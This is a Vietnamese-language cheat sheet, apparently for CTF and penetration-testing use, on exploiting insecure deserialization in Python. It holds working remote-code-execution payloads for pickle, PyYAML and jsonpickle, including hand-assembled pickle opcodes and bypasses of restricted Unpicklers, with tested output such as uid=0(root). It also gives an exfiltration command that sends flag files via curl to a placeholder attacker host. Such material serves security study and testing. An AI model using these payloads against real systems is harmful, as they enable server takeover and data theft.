# Insecure Deserialization với Python

Với Python, chỉ cần server đọc dữ liệu của bạn bằng `pickle` là bạn chạy được mã, không cần tìm gadget nào. YAML và jsonpickle cũng nguy hiểm y như vậy khi dùng sai hàm.

> **Môi trường đã chạy thử:** Python 3.12.16 và 3.14 (pickle), PyYAML 6.0.4 và 5.3.1, jsonpickle 4.1.4. Payload pickle được tạo cả trên Windows lẫn Linux để so sánh.

## Mục lục

- [pickle: chạy mã không cần gadget](#pickle-chạy-mã-không-cần-gadget)
- [Lấy được kết quả lệnh](#lấy-được-kết-quả-lệnh)
- [Payload tạo trên Windows không chạy trên Linux](#payload-tạo-trên-windows-không-chạy-trên-linux)
- [Viết tay payload pickle](#viết-tay-payload-pickle)
- [Nhận diện pickle](#nhận-diện-pickle)
- [Vượt Unpickler giới hạn lớp](#vượt-unpickler-giới-hạn-lớp)
- [PyYAML](#pyyaml)
- [jsonpickle](#jsonpickle)
- [Pickle hay ẩn ở đâu](#pickle-hay-ẩn-ở-đâu)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Tham khảo](#tham-khảo)

## pickle: chạy mã không cần gadget

pickle không chỉ lưu dữ liệu, nó lưu cả **cách dựng lại** đối tượng. Một lớp có phương thức `__reduce__` nói với pickle rằng: "muốn dựng lại tôi thì hãy gọi hàm này với các đối số này". Bạn chỉ việc tự viết lớp đó:

```python
import base64
import os
import pickle


class RCE:
    def __reduce__(self):
        # Khi giải tuần tự hoá, pickle sẽ gọi os.system("id")
        return (os.system, ("id",))


print(base64.b64encode(pickle.dumps(RCE())).decode())
```

Server gọi `pickle.loads` với dữ liệu này là lệnh `id` chạy (đã thử). Server không cần có lớp `RCE`, vì payload chỉ chứa lời gọi tới `os.system` chứ không chứa lớp của bạn.

## Lấy được kết quả lệnh

`os.system` trả về mã thoát (số `0`), còn kết quả lệnh in ra màn hình của server, bạn không thấy được. Nếu ứng dụng hiển thị lại đối tượng vừa giải tuần tự hoá, hãy để pickle trả về **chuỗi kết quả**:

```python
import subprocess


class RCE:
    def __reduce__(self):
        return (subprocess.check_output, (["sh", "-c", "cat /flag*"],))
```

hoặc dùng `eval`:

```python
class RCE:
    def __reduce__(self):
        return (eval, ("__import__('os').popen('id').read()",))
```

Thường thì ứng dụng mong nhận về một dict rồi in một khoá trong đó, ví dụ `data['username']`. Khi đó hãy để `eval` dựng luôn dict đó, với giá trị là kết quả lệnh:

```python
class RCE:
    def __reduce__(self):
        return (eval, ("{'username': __import__('os').popen('id').read()}",))
```

Cả ba cách đều đã thử: `pickle.loads` trả về đúng kết quả lệnh, cách thứ ba trả về dict có `username` là `uid=0(root)...`.

## Payload tạo trên Windows không chạy trên Linux

pickle ghi lại **tên module thật** của hàm. Trên Linux, `os.system` thực chất là `posix.system`. Trên Windows, nó là `nt.system`. Payload tạo trên Windows mang theo chữ `nt`, đem lên server Linux sẽ lỗi:

```text
ModuleNotFoundError: No module named 'nt'
```

Kết quả thử với cùng một script ở trên: Windows cho ra `gASVGgAAAAAAAACMAm50...` (có `nt`), Linux cho ra `gASVHQAAAAAAAACMBXBvc2l4...` (có `posix`). Ba cách tránh:

- Chạy script trong WSL hoặc Docker: `docker run --rm -v "$PWD:/w" python:3.12-slim python /w/tao_pickle.py`.
- Dùng `subprocess.check_output` hoặc `eval` như mục trên. Hai hàm này có cùng tên module trên mọi hệ điều hành.
- Viết tay payload như mục sau.

## Viết tay payload pickle

pickle thực chất là một ngôn ngữ máy ngăn xếp nho nhỏ. Payload dưới đây viết bằng tay, chạy trên mọi hệ điều hành vì gọi thẳng `os.system`:

```python
payload = b"cos\nsystem\n(S'id'\ntR."
```

`pickletools.dis(payload)` giải thích từng lệnh:

```text
    0: c    GLOBAL     'os system'
   11: (    MARK
   12: S        STRING     'id'
   18: t        TUPLE      (MARK at 11)
   19: R    REDUCE
   20: .    STOP
```

| Lệnh | Ý nghĩa |
|---|---|
| `c` + `module\ntên\n` | Nạp `module.tên` (ở đây là `os.system`) lên ngăn xếp |
| `(` | Đánh dấu chỗ bắt đầu danh sách đối số |
| `S'...'\n` | Một chuỗi |
| `t` | Gom mọi thứ từ dấu `(` gần nhất thành một tuple |
| `)` | Một tuple rỗng |
| `R` | Gọi hàm với tuple đối số, kết quả nằm lại trên ngăn xếp |
| `.` | Kết thúc, trả về thứ trên đỉnh ngăn xếp |

Payload viết tay dùng giao thức 0 (chỉ gồm chữ ASCII), Python 2 lẫn Python 3 đều đọc được.

## Nhận diện pickle

| Đầu chuỗi base64 | Byte đầu | Giao thức |
|---|---|---|
| `gASV` | `80 04 95` | 4, mặc định của Python 3.8 đến 3.13 |
| `gAWV` | `80 05 95` | 5, mặc định từ Python 3.14 |
| `gAN` | `80 03` | 3 |
| `gAJ` | `80 02` | 2 |
| Không có tiền tố cố định | Chữ ASCII như `cos`, `(dp0`, kết thúc bằng dấu `.` | 0, dạng văn bản |

Giao thức mặc định đã kiểm tra trên Python 3.12 (`4`) và 3.14 (`5`). Giải base64 ra mà thấy lẫn các chữ như `builtins`, `posix`, `__main__`, `collections` thì gần như chắc chắn là pickle.

## Vượt Unpickler giới hạn lớp

Tài liệu Python gợi ý giới hạn những gì pickle được nạp bằng cách ghi đè `find_class`. Bài CTF hay viết một phiên bản lỏng lẻo:

```python
class ChiBuiltins(pickle.Unpickler):
    def find_class(self, module, name):
        if module == "builtins":
            return super().find_class(module, name)
        raise pickle.UnpicklingError("cấm")
```

`os.system` bị chặn, nhưng `eval` lại nằm ngay trong `builtins`:

```python
payload = b"cbuiltins\neval\n(S\"__import__('os').popen('id').read()\"\ntR."
```

Bài chặn thêm `eval`, `exec`, `compile`, `open`? Vẫn còn `getattr` và `__import__`, cũng nằm trong `builtins`:

```python
# getattr(__import__('os'), 'system')('id')
payload = b"cbuiltins\ngetattr\n(cbuiltins\n__import__\n(S'os'\ntRS'system'\ntR(S'id'\ntR."
```

Đọc payload này theo bảng ở mục trước: nạp `getattr`, mở danh sách đối số, nạp `__import__`, gọi `__import__('os')`, thêm chuỗi `'system'`, gọi `getattr(os, 'system')`, rồi gọi hàm vừa lấy được với `('id',)`. Muốn lấy kết quả lệnh thì đi tiếp tới `popen('id').read()`:

```python
payload = b"cbuiltins\ngetattr\n(cbuiltins\ngetattr\n(cbuiltins\n__import__\n(S'os'\ntRS'popen'\ntR(S'id'\ntRS'read'\ntR)R."
```

Dấu `)` gần cuối là tuple rỗng, dùng để gọi `read()` không đối số. Ba payload trên đều đã thử với hai kiểu Unpickler kể trên, payload cuối trả về `uid=0(root)...`.

Danh sách cho phép chặt chẽ như ví dụ trong tài liệu Python (chỉ `range`, `complex`, `set`, `frozenset`, `slice`) thì không vượt được bằng cách này.

## PyYAML

| Payload | `yaml.load(..., Loader=yaml.Loader)`, `yaml.unsafe_load` | `FullLoader` | `safe_load` |
|---|---|---|---|
| `!!python/object/apply:os.system ["id"]` | Chạy | Chặn | Chặn |
| `!!python/object/apply:subprocess.check_output [["id"]]` | Chạy, trả về kết quả | Chặn | Chặn |
| `!!python/object/new:tuple [!!python/object/new:map [!!python/name:eval , ["__import__('os').popen('id').read()"]]]` | Chạy, trả về kết quả | Chặn trên 6.0.4, **chạy** trên 5.3.1 | Chặn |

Kết quả thử với PyYAML 6.0.4 và 5.3.1. Vài điều cần biết:

- Payload thứ ba lách `FullLoader` của bản cũ: `map(eval, [...])` tạo một bộ lặp, rồi `tuple(...)` buộc nó chạy hết, nghĩa là gọi `eval`. Lỗi này đã vá từ PyYAML 5.4.
- `yaml.load(du_lieu)` không truyền `Loader`: bản 6 báo `TypeError` vì thiếu đối số. Bản 5.1 đến 5.3 mặc định dùng `FullLoader`, nên payload thứ ba vẫn chạy (đã thử với 5.3.1).
- Trước bản 5.1, `yaml.load` mặc định không an toàn, mọi payload đều chạy (chưa thử).
- `UnsafeLoader` và `unsafe_load` làm đúng như tên gọi của chúng.

## jsonpickle

jsonpickle biến đối tượng Python thành JSON, và cũng lưu được "cách dựng lại" giống hệt pickle:

```json
{"py/reduce": [{"py/function": "os.system"}, {"py/tuple": ["id"]}]}
{"py/reduce": [{"py/type": "subprocess.check_output"}, {"py/tuple": [["id"]]}]}
```

Kết quả thử với jsonpickle 4.1.4: cả hai đều chạy với `jsonpickle.decode` mặc định, kể cả khi `safe=True` (mặc định của bản này). Dòng thứ hai trả về kết quả lệnh. Tham số `safe=True` chỉ chặn kiểu `py/repr` (gọi `eval` trên một chuỗi): payload `{"py/repr": "os/os.popen('id').read()"}` chỉ chạy khi ứng dụng truyền `safe=False`.

Nhận diện: JSON có các khoá `py/object`, `py/reduce`, `py/tuple`. Mã hoá base64 thì bắt đầu bằng `eyJweS9`.

## Pickle hay ẩn ở đâu

Danh sách để nhận diện, chưa thử từng thư viện:

- `pickle.load`, `pickle.loads`, `_pickle`, `cPickle` (Python 2), `dill`, `shelve`.
- `pandas.read_pickle`, `numpy.load(..., allow_pickle=True)`, `joblib.load`, `torch.load` (từ PyTorch 2.6, mặc định `weights_only=True` nên an toàn hơn).
- Session lưu phía server: Flask-Session bản cũ (lưu vào Redis hay tệp), Django dùng `PickleSerializer` (đã bị bỏ từ Django 5.0).
- Bộ nhớ đệm trong Redis hoặc Memcached chứa đối tượng đã pickle. Nếu có [SSRF tới Redis](../SSRF/README.md#redis-cổng-6379), bạn ghi được một giá trị pickle vào đúng khoá mà ứng dụng sẽ đọc.

## Khi không thấy kết quả

- **Lệnh chạy mà không thấy gì:** dùng `check_output` hay `eval` để trả kết quả về, hoặc gửi ra ngoài: `curl ATTACKER/?d=$(cat /flag* | base64 -w0)`, hoặc ghi vào thư mục tĩnh của ứng dụng (`static/` của Flask) rồi mở tệp đó.
- **`ModuleNotFoundError: No module named 'nt'`:** payload được tạo trên Windows, xem [mục trên](#payload-tạo-trên-windows-không-chạy-trên-linux).
- **`UnpicklingError` kèm tên hàm bị cấm:** Unpickler có giới hạn lớp, xem [mục vượt](#vượt-unpickler-giới-hạn-lớp).
- **Ứng dụng báo lỗi sau khi nạp:** bình thường thôi, lệnh đã chạy xong trước khi ứng dụng phát hiện ra dữ liệu sai kiểu.
- **Dữ liệu có chữ ký** (ví dụ dùng `itsdangerous`): phải có `SECRET_KEY` mới ký lại được.
- **Server chạy Python 2:** không đọc được giao thức 3 trở lên. Tạo với `pickle.dumps(obj, protocol=2)` hoặc dùng payload viết tay.

## Tham khảo

- [PayloadsAllTheThings: Python Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/Python.md)
- [PayloadsAllTheThings: Python Deserialization, mục PyYAML](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Insecure%20Deserialization/Python.md#pyyaml)
- [Python: pickle, mục Restricting Globals](https://docs.python.org/3/library/pickle.html#restricting-globals)
- [PyYAML: yaml.load(input) Deprecation](https://github.com/yaml/pyyaml/wiki/PyYAML-yaml.load%28input%29-Deprecation)
